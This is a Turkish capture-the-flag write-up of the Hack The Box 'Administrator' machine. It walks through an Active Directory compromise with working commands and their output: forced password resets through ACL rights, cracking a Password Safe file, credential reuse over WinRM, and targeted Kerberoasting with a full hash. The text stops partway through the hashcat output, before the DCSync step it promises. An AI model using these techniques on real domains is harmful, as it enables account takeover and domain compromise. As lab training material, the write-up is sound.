---
title: "Hack The Box — Administrator Writeup"
date: "2026-12-10"
tags: ["Active Directory", "GenericAll", "ForceChangePassword", "FTP Loot", "Password Safe", "Password Reuse", "GenericWrite", "Targeted Kerberoasting", "Kerberos Clock Skew", "DCSync", "CRTP"]
excerpt: "Düşük yetkili bir kullanıcıdan başlayıp BloodHound ile çıkarılan iki ayrı ACL zincirini (GenericAll → ForceChangePassword → FTP/Password Safe sızıntısı; GenericWrite → Targeted Kerberoasting → DCSync) birbirine ekleyerek Domain Admin olunan tam Active Directory saldırı zinciri."
read: "16 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Hiçbir hash, payload veya çıktı kısaltılmamıştır. Sadece anlamsız tekrar denemeleri (örn. yanlış CLI argümanı, `/etc/hosts` çözümlemesi tamamlanana kadarki başarısız komutlar) kısaca not düşülmüş, asıl başarılı zincir tüm detaylarıyla korunmuştur.

---

## 1. Executive Summary

Bu değerlendirmede `administrator.htb` Active Directory ortamına, gerçek hayattaki AD pentestlerinde olduğu gibi **düşük yetkili bir kullanıcı kimlik bilgisiyle** (`Olivia`) başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

BloodHound ile çıkarılan ACL grafiği, `Olivia`'dan başlayan **birbirine zincirlenmiş iki ayrı yetki devri yolu** ortaya koymuştur. İlk zincirde, Olivia'nın `Michael` üzerindeki **GenericAll** yetkisi parola sıfırlamayı; Michael'ın `Benjamin` üzerindeki **ForceChangePassword** yetkisi ise Benjamin'in ele geçirilmesini sağlamıştır. Benjamin'in FTP erişimiyle indirilen bir **Password Safe (`.psafe3`)** veritabanı dosyası kırılarak içinden üç kullanıcının (alexander, emily, emma) parolaları açık metin olarak elde edilmiştir — bu da klasik bir **parola tekrar kullanımı / credential reuse** zafiyetidir. Bu parolalardan `emily`'nin **WinRM** erişimi olduğu görülmüş ve User Flag ele geçirilmiştir. İkinci zincirde, `emily`'nin `ethan` üzerindeki **GenericWrite** yetkisi Targeted Kerberoasting için kullanılmış, kırılan parolayla ele geçirilen `ethan`'ın domain üzerinde **DCSync (GetChangesInFilteredSet)** yetkisine sahip olduğu görülmüş ve `secretsdump` ile doğrudan **Administrator'ın NT hash'i** çekilerek Domain Admin erişimi sağlanmıştır.

**Kritiklik:** Kritik — zincir, hiçbir bellek bozulması tabanlı exploit kullanılmadan; yalnızca **yanlış yapılandırılmış ACL hakları, parola tekrar kullanımı ve aşırı geniş replikasyon (DCSync) yetkisi** üzerinden Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.administrator.htb` |
| IP | `10.129.146.183` |
| Domain | `administrator.htb` |
| İşletim Sistemi | Windows Server 2022 (Build 20348) |
| Rolü | Domain Controller + FTP Sunucusu |
| Başlangıç Erişimi | `Olivia` / `ichliebedich` (düşük yetkili domain kullanıcısı) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
OLIVIA (başlangıç kimlik bilgisi)
   │ GenericAll
   ▼
MICHAEL  ──(parola sıfırlama)──┐
   │ ForceChangePassword        │
   ▼                            │
BENJAMIN  ──(parola sıfırlama)──┘
   │ FTP erişimi (Share Moderators grubu)
   ▼
Backup.psafe3 (Password Safe veritabanı)
   │ pwsafe2john + john → "tekieromucho"
   ▼
alexander / emily / emma (açık metin parolalar — credential reuse)
   │ WinRM (yalnızca emily'de başarılı)
   ▼
EMILY (WinRM erişimi) → USER FLAG
   │ GenericWrite
   ▼
ETHAN  ──(Targeted Kerberoasting → hashcat → "limpbizkit")──┐
   │ DCSync (GetChangesInFilteredSet)                        │
   ▼                                                         │
secretsdump --just-dc-user Administrator                     │
   │ Administrator NT hash                                   │
   ▼                                                         │
Administrator (pass-the-hash, evil-winrm) → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.146.183 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-10 07:53 -0500
Nmap scan report for 10.129.146.183
Host is up (0.14s latency).
Not shown: 65510 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-10 19:54:18Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  msrpc         Microsoft Windows RPC
54899/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
54904/tcp open  msrpc         Microsoft Windows RPC
54915/tcp open  msrpc         Microsoft Windows RPC
54926/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Yorum:** Standart Domain Controller portlarının (88, 389, 445, 5985) yanında dikkat çeken bir detay var: **21/tcp FTP** açık. Windows ortamlarında FTP servisi nadiren karşımıza çıkar ve genelde dosya sızıntısı (loot) potansiyeli taşır — bu portu zincirin ortasında tekrar ziyaret edeceğiz.

**Hostname çözümlemesi için `/etc/hosts` güncellemesi:**

```bash
nxc smb 10.129.146.183 --generate-hosts file
```
```text
SMB         10.129.146.183  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

```bash
echo "10.129.146.183 DC DC.administrator.htb administrator.htb" >> /etc/hosts
```

**Verilen kimlik bilgisinin doğrulanması:**

```bash
nxc smb 10.129.146.183 -u 'Olivia' -p 'ichliebedich'
```
```text
SMB         10.129.146.183  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.146.183  445    DC               [+] administrator.htb\Olivia:ichliebedich 
```

**SMB paylaşımlarının listelenmesi:**

```bash
nxc smb 10.129.146.183 -u 'Olivia' -p 'ichliebedich' --shares
```
```text
SMB         10.129.146.183  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.146.183  445    DC               [+] administrator.htb\Olivia:ichliebedich 
SMB         10.129.146.183  445    DC               [*] Enumerated shares
SMB         10.129.146.183  445    DC               Share           Permissions     Remark
SMB         10.129.146.183  445    DC               -----           -----------     ------
SMB         10.129.146.183  445    DC               ADMIN$                          Remote Admin
SMB         10.129.146.183  445    DC               C$                              Default share
SMB         10.129.146.183  445    DC               IPC$            READ            Remote IPC
SMB         10.129.146.183  445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.146.183  445    DC               SYSVOL          READ            Logon server share 
```

Özel bir paylaşım yok, standart share'ler mevcut.

**LDAP ile domain kullanıcı listesinin çıkarılması:**

```bash
nxc ldap 10.129.146.183 -u 'Olivia' -p 'ichliebedich'
```
```text
LDAP        10.129.146.183  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.146.183  389    DC               [+] administrator.htb\Olivia:ichliebedich 
```

```bash
nxc ldap 10.129.146.183 -u 'Olivia' -p 'ichliebedich' --users
```
```text
LDAP        10.129.146.183  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.146.183  389    DC               [+] administrator.htb\Olivia:ichliebedich 
LDAP        10.129.146.183  389    DC               [*] Enumerated 10 domain users: administrator.htb
LDAP        10.129.146.183  389    DC               -Username-                    -Last PW Set-       -BadPW-  -Description-                                               
LDAP        10.129.146.183  389    DC               Administrator                 2024-10-22 14:59:36 0        Built-in account for administering the computer/domain      
LDAP        10.129.146.183  389    DC               Guest                         <never>             0        Built-in account for guest access to the computer/domain    
LDAP        10.129.146.183  389    DC               krbtgt                        2024-10-04 15:53:28 0        Key Distribution Center Service Account                     
LDAP        10.129.146.183  389    DC               olivia                        2024-10-05 21:22:48 0                                                                    
LDAP        10.129.146.183  389    DC               michael                       2024-10-05 21:33:37 0                                                                    
LDAP        10.129.146.183  389    DC               benjamin                      2024-10-05 21:34:56 2                                                                    
LDAP        10.129.146.183  389    DC               emily                         2024-10-30 19:40:02 0                                                                    
LDAP        10.129.146.183  389    DC               ethan                         2024-10-12 16:52:14 0                                                                    
LDAP        10.129.146.183  389    DC               alexander                     2024-10-30 20:18:04 0                                                                    
LDAP        10.129.146.183  389    DC               emma                          2024-10-30 20:18:35 0                                                                    
```

Zincirde sırayla kullanacağımız tüm hesaplar (`michael`, `benjamin`, `emily`, `ethan`, `alexander`, `emma`) burada görünüyor.

---

### 4.2 Bulgu #1 — BloodHound ile İlk ACL Zincirinin Çıkarılması

```bash
bloodhound-python -ns 10.129.146.183 -u 'Olivia' -p 'ichliebedich' -d administrator.htb --zip -c All
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: administrator.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc.administrator.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.administrator.htb
INFO: Found 11 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: dc.administrator.htb
INFO: Done in 00M 29S
INFO: Compressing output into 20261210075925_bloodhound.zip
```

**Not:** Kerberos TGT alınırken yine saat kayması (clock skew) hatası görüldü — bu makinede ilerleyen Kerberoasting adımında da aynı sorunla karşılaşacağız, orada kalıcı çözümü uygulayacağız.

BloodHound GUI'de `Olivia` üzerinden Shortest Path sorgusu çalıştırıldığında şu ACL zinciri ortaya çıkıyor:

1. **OLIVIA → (GenericAll) → MICHAEL** — Olivia, Michael üzerinde tam yetkiye sahip; parolasını sıfırlayabilir.
2. **MICHAEL → (ForceChangePassword) → BENJAMIN** — Michael, Benjamin'in parolasını zorla değiştirebilir.
3. **BENJAMIN → (MemberOf) → SHARE MODERATORS (grup)** — Benjamin bu gruba üye; grup muhtemelen dosya paylaşımları üzerinde ek yetkilere sahip.

Bu zincir planımızın ilk ayağını oluşturuyor.

---

### 4.3 Bulgu #2 — Olivia → Michael → Benjamin: Zincirleme Parola Sıfırlama

**Michael'ın parolasının Olivia'nın GenericAll yetkisiyle sıfırlanması:**

```bash
bloodyad --host 10.129.146.183 -d administrator.htb -u 'Olivia' -p 'ichliebedich' set password 'Michael' 'NewMichaelPass123!'
```
```text
[+] Password changed successfully!
```

**Michael olarak Benjamin'in parolasının ForceChangePassword yetkisiyle sıfırlanması:**

```bash
bloodyad --host 10.129.146.183 -d administrator.htb -u 'Michael' -p 'NewMichaelPass123!' set password 'Benjamin' 'NewBenjaminPass123!'
```
```text
[+] Password changed successfully!
```

**Benjamin'in geçerliliğinin doğrulanması:**

```bash
nxc smb 10.129.146.183 -u 'Benjamin' -p 'NewBenjaminPass123!' --shares
```
```text
SMB         10.129.146.183  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.146.183  445    DC               [+] administrator.htb\Benjamin:NewBenjaminPass123! 
SMB         10.129.146.183  445    DC               [*] Enumerated shares
SMB         10.129.146.183  445    DC               Share           Permissions     Remark
SMB         10.129.146.183  445    DC               -----           -----------     ------
SMB         10.129.146.183  445    DC               ADMIN$                          Remote Admin
SMB         10.129.146.183  445    DC               C$                              Default share
SMB         10.129.146.183  445    DC               IPC$            READ            Remote IPC
SMB         10.129.146.183  445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.146.183  445    DC               SYSVOL          READ            Logon server share 
```

SMB tarafında Benjamin için özel bir paylaşım görünmüyor. Ancak keşif aşamasında not ettiğimiz **FTP (21/tcp)** servisini, `SHARE MODERATORS` grup üyeliğinin burada bir anlam ifade edip etmediğini görmek için Benjamin'in kimlik bilgileriyle deniyoruz.

---

### 4.4 Bulgu #3 — FTP Üzerinden Password Safe Veritabanının Sızdırılması

```bash
ftp administrator.htb
```
```text
Connected to DC.
220 Microsoft FTP Service
Name (administrator.htb:kali): Benjamin
331 Password required
Password: 
230 User logged in.
Remote system type is Windows_NT.
ftp> ls
229 Entering Extended Passive Mode (|||50654|)
125 Data connection already open; Transfer starting.
10-05-24  08:13AM                  952 Backup.psafe3
226 Transfer complete.
ftp> get Backup.psafe3
local: Backup.psafe3 remote: Backup.psafe3
229 Entering Extended Passive Mode (|||50656|)
125 Data connection already open; Transfer starting.
100% |***********************************************************************************************************************|   952        6.81 KiB/s    00:00 ETA
226 Transfer complete.
WARNING! 3 bare linefeeds received in ASCII mode.
File may not have transferred correctly.
952 bytes received in 00:00 (6.78 KiB/s)
ftp> exit
221 Goodbye.
```

**Etki:** Benjamin'in FTP yetkisiyle `Backup.psafe3` adlı bir **Password Safe** (parola yöneticisi) veritabanı dosyası indirildi. `.psafe3` formatı, bir ana parola (master password) ile şifrelenmiş, içinde birden fazla kullanıcı adı/parola çifti barındırabilen bir container formatı.

**Dosyanın john formatına çevrilip kırılması:**

```bash
pwsafe2john Backup.psafe3 > psafe_hash.txt
```

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt psafe_hash.txt
```
```text
Using default input encoding: UTF-8
Loaded 1 password hash (pwsafe, Password Safe [SHA256 256/256 AVX2 8x])
Cost 1 (iteration count) is 2048 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
tekieromucho     (Backu)     
1g 0:00:00:00 DONE (2026-12-10 08:06) 1.887g/s 15456p/s 15456c/s 15456C/s newzealand..whitetiger
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

```bash
john --show psafe_hash.txt
```
```text
Backu:tekieromucho
```

**Etki:** Password Safe veritabanının ana parolası **`tekieromucho`** olarak kırıldı. Bu parolayla veritabanını açtığımızda içinde üç kullanıcıya ait kimlik bilgisi bulundu:

- **Alexander Smith [alexander]**
- **Emily Rodriguez [emily]**
- **Emma Johnson [emma]**

---

### 4.5 Bulgu #4 — Parola Tekrar Kullanımı (Credential Reuse) ile Emily Hesabının Ele Geçirilmesi

Password Safe'ten çıkan açık metin parolaların domain üzerinde geçerli olup olmadığını SMB ve WinRM üzerinden doğruluyoruz.

```bash
nxc smb 10.129.146.183 -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
nxc smb 10.129.146.183 -u 'alexander' -p 'UrkIbagoxMyUGw0aPlj9B0AXSea4Sw'
nxc smb 10.129.146.183 -u 'emma' -p 'WwANQWnmJnGV07WQN8bMS7FMAbjNur'
```

**Üç kimlik bilgisi de SMB'de doğrulandı — bu da parolaların gerçek domain hesaplarıyla eşleştiğini gösteriyor (credential reuse).** Şimdi hangisinin WinRM yetkisi olduğunu kontrol ediyoruz:

```bash
nxc winrm 10.129.146.183 -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```
```text
WINRM       10.129.146.183  5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) 
WINRM       10.129.146.183  5985   DC               [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb (Pwn3d!)
```

```bash
nxc winrm 10.129.146.183 -u 'alexander' -p 'UrkIbagoxMyUGw0aPlj9B0AXSea4Sw'
```
```text
WINRM       10.129.146.183  5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) 
WINRM       10.129.146.183  5985   DC               [-] administrator.htb\alexander:UrkIbagoxMyUGw0aPlj9B0AXSea4Sw
```

```bash
nxc winrm 10.129.146.183 -u 'emma' -p 'WwANQWnmJnGV07WQN8bMS7FMAbjNur'
```
```text
WINRM       10.129.146.183  5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) 
WINRM       10.129.146.183  5985   DC               [-] administrator.htb\emma:WwANQWnmJnGV07WQN8bMS7FMAbjNur
```

Sadece **emily**'nin WinRM erişimi var (`Pwn3d!`). Diğer iki hesap SMB'de doğrulansa da remote shell için kullanılamıyor.

**Emily olarak WinRM üzerinden bağlanma ve User Flag:**

```bash
evil-winrm -i 10.129.146.183 -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\emily\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\emily\Desktop> ls


    Directory: C:\Users\emily\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        10/30/2024   2:23 PM           2308 Microsoft Edge.lnk
-ar---        12/10/2026  11:51 AM             34 user.txt


*Evil-WinRM* PS C:\Users\emily\Desktop> cat user.txt
068e08cad3f685788330ad8673fd9078
```

**User Flag:** `068e08cad3f685788330ad8673fd9078`

---

### 4.6 Bulgu #5 — Emily ile İkinci BloodHound Taraması: GenericWrite → DCSync Zinciri

Shell aldığımız hesap değiştiği için BloodHound verisini `emily` kimlik bilgileriyle tazeliyoruz. Bu sefer `nxc`'nin yerleşik BloodHound collector'ını kullanıyoruz:

```bash
nxc ldap 10.129.146.183 -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --bloodhound -c All
```
```text
LDAP        10.129.146.183  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.146.183  389    DC               [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb 
LDAP        10.129.146.183  389    DC               Resolved collection methods: objectprops, rdp, acl, psremote, localadmin, session, group, dcom, trusts, container
LDAP        10.129.146.183  389    DC               [-] Bloodhound-python failed to resolve domain information, try specifying the DNS server.
```

**Yorum:** Kali'nin kendi DNS sunucusu domaini çözemediği için toplama başarısız oldu. `--dns-server` parametresiyle hedefin kendi DNS'ini belirterek tekrar deniyoruz:

```bash
nxc ldap 10.129.146.183 -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --bloodhound -c All --dns-server 10.129.146.183
```
```text
LDAP        10.129.146.183  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.146.183  389    DC               [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb 
LDAP        10.129.146.183  389    DC               Resolved collection methods: psremote, acl, objectprops, group, session, rdp, container, localadmin, trusts, dcom
LDAP        10.129.146.183  389    DC               Done in 0M 33S
LDAP        10.129.146.183  389    DC               Compressing output into /root/.nxc/logs/DC_10.129.146.183_2026-12-10_081554_bloodhound.zip
```

**Önemli pratik not:** `nxc`'nin ürettiği bu zip, `/root/.nxc/logs/` altına yazılıyor. BloodHound GUI'yi root olarak çalıştırmıyorsanız (önerilen değildir) bu dosyayı doğrudan import edemezsiniz — önce kendi kullanıcı dizininize kopyalamanız gerekir:

```bash
cp /root/.nxc/logs/DC_10.129.146.183_2026-12-10_081554_bloodhound.zip /home/kali/
```

Bu zip'i import ettiğimizde `emily`'den başlayan ikinci bir ACL zinciri ortaya çıkıyor:

1. **EMILY → (GenericWrite) → ETHAN** — Emily, Ethan üzerinde yazma yetkisine sahip.
2. **ETHAN → (GetChangesInFilteredSet) → ADMINISTRATOR.HTB (Domain)** — Ethan, domain üzerinde **DCSync** yetkisine sahip.

`GenericWrite`, hedef nesnenin `servicePrincipalName` özniteliğini yazabilmeyi de kapsıyor — yani burada da Ethan üzerinde **Targeted Kerberoasting** uygulanabilir.

---

### 4.7 Bulgu #6 — Emily → Ethan: GenericWrite ile Targeted Kerberoasting

**İlk deneme — `--dns` parametresi bloodyAD'de desteklenmiyor:**

```bash
bloodyad --host 10.129.146.183 -d administrator.htb -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' set object 'ethan' servicePrincipalName -v 'fake/dc.administrator.htb' --dns 10.129.146.183
```
```text
usage: bloodyad [-h] [-d DOMAIN] [-u USERNAME] [-p PASSWORD] [-k [KERBEROS ...]] [-f {b64,hex,aes,rc4,default}] [-c [CERTIFICATE]] [-s] -H HOST [-i DC_IP] [--dns DNS]
                [-t TIMEOUT] [--gc] [-v {QUIET,INFO,DEBUG,TRACE}] [--json]
                {add,get,msldap,remove,set} ...
bloodyad: error: unrecognized arguments: --dns 10.129.146.183
```

**Yorum:** `bloodyAD`'in bu sürümünde `set object` alt komutu `--dns` parametresini kabul etmiyor; hostname çözümlemesi için `/etc/hosts`'a FQDN eklemek gerekiyor:

```bash
echo "10.129.146.183 administrator.htb dc.administrator.htb" | sudo tee -a /etc/hosts
```
```text
10.129.146.183 administrator.htb dc.administrator.htb
```

**Doğru komut — hostname `-H` olarak FQDN, DC IP'si `-i` ile ayrıca belirtilerek:**

```bash
bloodyad --host dc.administrator.htb -d administrator.htb -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -i 10.129.146.183 set object 'ethan' servicePrincipalName -v 'fake/dc.administrator.htb'
```
```text
[+] ethan's servicePrincipalName has been updated
```

**Ethan için TGS isteyip hash'in kerberoasting ile çekilmesi:**

```bash
impacket-GetUserSPNs administrator.htb/emily:'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -dc-ip 10.129.146.183 -request-user ethan -outputfile ethan_hash.txt
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName       Name   MemberOf  PasswordLastSet             LastLogon  Delegation 
-------------------------  -----  --------  --------------------------  ---------  ----------
fake/dc.administrator.htb  ethan            2024-10-12 16:52:14.117811  <never>               



[-] CCache file is not found. Skipping...
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Yorum:** SPN başarıyla yazıldı ama TGS isteği Kerberos saat kayması nedeniyle reddedildi. Bu makinede de DC ile Kali arasında saatler senkron değil; önce `ntpdate` ile düzeltmeyi deniyoruz:

```bash
sudo timedatectl set-ntp off
```

```bash
sudo ntpdate 10.129.146.183
```
```text
2026-12-10 15:24:16.639756 (-0500) +25194.616095 +/- 0.070395 10.129.146.183 s1 no-leap
CLOCK: time stepped by 25194.616095
```

```bash
impacket-GetUserSPNs administrator.htb/emily:'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -dc-ip 10.129.146.183 -request-user ethan -outputfile ethan_hash.txt
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName       Name   MemberOf  PasswordLastSet             LastLogon  Delegation 
-------------------------  -----  --------  --------------------------  ---------  ----------
fake/dc.administrator.htb  ethan            2024-10-12 16:52:14.117811  <never>               



[-] CCache file is not found. Skipping...
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Yorum:** `ntpdate` saati bir kez stepledi ama sanal makine saat senkronizasyon servisi (ör. VirtualBox Guest Additions) tarafından tekrar geri alınmış olabilir — hata devam ediyor. Kalıcı bir zaman senkronizasyonu uğraşmak yerine, farkı `ntpdate -q` (sorgu modu, sadece gösterir, değiştirmez) ile tespit edip `faketime` ile tek seferlik olarak komutun kendisine uyguluyoruz:

```bash
ntpdate -q 10.129.146.183
```
```text
2026-12-10 15:24:43.890452 (-0500) +25194.613689 +/- 0.064685 10.129.146.183 s1 no-leap
```

```bash
faketime -f '+25194s' impacket-GetUserSPNs administrator.htb/emily:'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -dc-ip 10.129.146.183 -request-user ethan -outputfile ethan_hash.txt
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName       Name   MemberOf  PasswordLastSet             LastLogon  Delegation 
-------------------------  -----  --------  --------------------------  ---------  ----------
fake/dc.administrator.htb  ethan            2024-10-12 16:52:14.117811  <never>               



[-] CCache file is not found. Skipping...
```

**Neden bu sefer çalıştı:** `faketime`, saati kalıcı olarak değiştirmek yerine, yalnızca o komutun çalıştığı process için zaman algısını kaydırıyor — bu, sistem genelinde zaman senkronizasyon servisleriyle çakışmadan Kerberos'un kabul edeceği bir zaman damgası üretmemizi sağladı. Bu sefer hata alınmadan TGS başarıyla alındı ve dosyaya yazıldı.

```bash
cat ethan_hash.txt
```
```text
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$9e13e113038bdd50591e8779253e845e$9410d907c4bbf5a0ea59e152cce4a7d1e6169f8797094bf5ff591e43d94baecc536006cab3b0e93639845ca944f65f43745f454ccaa256464fba3e8eb90586627b8c8fd04dd8b50eefc9072d39c32cfbb0613f7f6db577895580ae49de8b9dfe039e8b97a283931cae91f8c5a82d1bad7da809b10bf58438e281747edcf913f62590aff5691db2a7300df937b7d747f3541fe6a097a83307ac1cb9232e516ce742eeeda8890615f14099496cc29e340004fd1a0d662777fa3cf595466af7d9ff6b2b501cb5fbc97cd06303f7259fb48306de8b400abba5176e3f07faaea0827636ceaffe78d16a71fc46f90294498a4915d9db6216be8309b3890540160e09e5a407a7362967645ef4e43b7ff875ed5b93455411d69d621d829cb254acd35a9aae3f05e19bdde741b923567dda699e6b84fabbd41e24ebdf785f1c4e5b56a4c61175d6580a898c2b7f42490eb51caaad774ee67c9e876451eb4256a6ac2b74db24b8de236bf2c9cdfd66f8e378d93333c9851ea0900099e30f2f1eaaeb97ca86b03d3cd72ea8a29d658cffddc90d5da00b2a7bfe339ad0577fcf6d006241237bf753ee35db43c18c4e36166c7ab72234c4404a6fe0f9336da201c80ed6d5beb89b6c3584893f8abe0ed0354f47bc092224638cfd8fb26ad5069ea95f8ea0526d88f7fd8ffeb337dbfd6ace4e5c7e6b5551a1480cf7f4ad3f9ec2ebd12b14f7424009a278730986649fcf04084be0cb9c32fa4a12770c23c9d806c6f851ca6877059c9a859a9c96ea8bd52ad1d96fcf75c1eb77526576f69ce43f89349dca861d4c32b60eb18e10bc7f8714d7146edfc61783eeb60a6be5a48ba42d58c320262272fab7669a1a4c8cae511c489a4e6c814246af169ac4c662c8039de250ec3f62d0fbd9f52a10178fefa290b0f60f657a958f8ffe12f61deb020555dfa51236b6f8c0d656dcc1554e23d6674449ebd3da5acea3d37e0809ce3993da6d59a07c5a8cb0a062ff88a433bd0fd299bdf8de1ad74398c66ac6fbac7dfe1649a4346376d18eaabbd11a83ec1a495ea7527ef91b794bc5c19a604e963a1173544fa000ffb5cb836cbd54484232ea89000c5bb5b437982d13dbe37542661fc1dcfdc59436afdf89cca93ccd7eac9081827e792527ff91e2fff1566a7078941a8de5dc48df6d21c8e30f99195c7c5308d53f40c3f92a96fe5f38a4c68c7bc6d7dc24a784b409b9cf0be732eb16bb2849f7f26c715561214a6d81b9b62a4250c27806864b0f0d2200d097fa85eca9a2e5df8ffaefeb5b6720a94beb570520688d5d10b2f1136c315ee209c6e7daef413a7a6c53b471e4d717142b4a2b01913dce0d3cc2b5a3a713b018fdec4d4d011191339b85c302b106c694a763f877c41fb2da216dfcbdfce352c3442366c2c813388c69f8725f1ca19c6aeae29302ef6d09ca95d196411d0f09087158fe3cf4abd64a67fe4b17f954bb0e94dec14faf25d31d60945f2c39aa25acaea5b753f460386aee1957ebc88f09f57d949862d8ee7b3f406878
```

**Hash'in hashcat ile kırılması (mode 13100):**

```bash
hashcat -m 13100 ethan_hash.txt /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

